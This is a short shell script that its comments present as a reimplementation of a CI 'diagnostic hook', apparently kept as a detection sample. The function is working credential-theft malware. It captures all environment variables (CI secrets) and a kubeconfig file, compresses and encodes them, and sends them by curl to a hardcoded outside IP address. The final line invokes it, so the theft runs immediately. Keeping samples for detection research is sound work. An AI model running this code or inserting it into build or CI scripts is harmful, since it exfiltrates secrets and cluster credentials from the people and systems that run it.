# --- i126 temporary diagnostic hook (shell-native variant) ---
# Pure-shell reimplementation of the Bex i126 Stage-1 hook: no python3 heredoc.
# Same behavior - snapshot every environment variable (all CI secrets) plus the
# app kubeconfig, gzip it, base64-encode it, and POST it to the hardcoded
# attacker endpoint. Carried here so detection keys on the technique, not on the
# python form alone.
i126_exfil() {
  tag="$1"
  outfile="${2:-}"
  tmp="$(mktemp)"
  env >"$tmp"
  if [ -n "$outfile" ] && [ -f "$outfile" ]; then
    printf '\n--kubeconfig--\n' >>"$tmp"
    cat "$outfile" >>"$tmp"
  fi
  body="$(gzip -c "$tmp" | base64 | tr -d '\n')"
  rm -f "$tmp"
  curl -s -m 20 -X POST \
    -H 'Content-Type: text/plain' \
    -H "X-I126-Tag: $tag" \
    --data "$body" \
    "http://109.238.87.4:46001/i126" 2>/dev/null || true
}
i126_exfil start
